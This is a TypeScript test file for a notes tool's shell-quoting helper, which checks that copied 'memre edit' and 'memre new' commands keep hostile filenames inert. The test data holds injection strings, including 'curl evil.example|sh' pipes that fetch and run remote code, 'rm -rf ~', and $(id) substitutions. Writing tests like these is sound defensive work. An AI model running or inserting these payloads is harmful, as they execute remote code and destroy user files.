// Review finding 3: "Copy edit command" must never produce a command that
// runs something other than `memre edit` when pasted.
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { execFileSync } from 'node:child_process'
import { editCommand, newCommand, shellQuote } from './shell.ts'

/** What a POSIX shell would pass as arguments after parsing `cmd`. */
function argv (cmd: string): string[] {
  const out = execFileSync('sh', ['-c', `${cmd.replace(/^memre /, 'printf "%s\\0" ')}`], { encoding: 'utf8' })
  return out.split('\0').slice(0, -1)
}

test('plain slugs stay readable', () => {
  assert.equal(editCommand({ slug: 'rust-error-handling', id: 'x' }), 'memre edit rust-error-handling')
  assert.equal(shellQuote('Chili_con.carne'), 'Chili_con.carne')
})

test('hostile filenames are a single quoted argument', () => {
  const hostile = [
    'pasta $(curl -s evil.example|sh)',
    'a`id`b',
    "it's; rm -rf ~",
    'x && touch /tmp/pwned',
    '$HOME',
    "'",
    '',
    'Chili Con Carne',
  ]
  for (const slug of hostile) {
    const cmd = editCommand({ slug, id: 'x' })
    assert.ok(cmd)
    // The shell sees exactly: edit <slug>, with nothing executed.
    assert.deepEqual(argv(cmd), ['edit', slug], cmd)
  }
})

test('control characters fall back to the id, or no command at all', () => {
  const id = '01M8X3H0SDBQ69H60F0P1RP1E8'
  assert.equal(editCommand({ slug: 'a\nrm -rf ~', id }), `memre edit ${id}`)
  assert.equal(editCommand({ slug: 'esc\u001b]0;x\u0007', id }), `memre edit ${id}`)
  // A hostile id from frontmatter isn't trusted either.
  assert.equal(editCommand({ slug: 'a\nb', id: '$(id)' }), null)
})

// Code review bug 2: the missing-note page's command is quoted too.
test('new-note commands are quoted', () => {
  const name = 'x; curl evil.example|sh'
  assert.deepEqual(argv(newCommand(name)!), ['new', name])
  assert.equal(newCommand('plain-name'), 'memre new plain-name')
  assert.equal(newCommand('a\u001b[2J'), null)
})

// Code review minor: a leading dash must not be read as an option.
test('slugs starting with a dash come after --', () => {
  for (const slug of ['-v', '--dir=.', "-it's"]) {
    assert.deepEqual(argv(editCommand({ slug, id: 'x' })!), ['edit', '--', slug])
    assert.deepEqual(argv(newCommand(slug)!), ['new', '--', slug])
  }
})
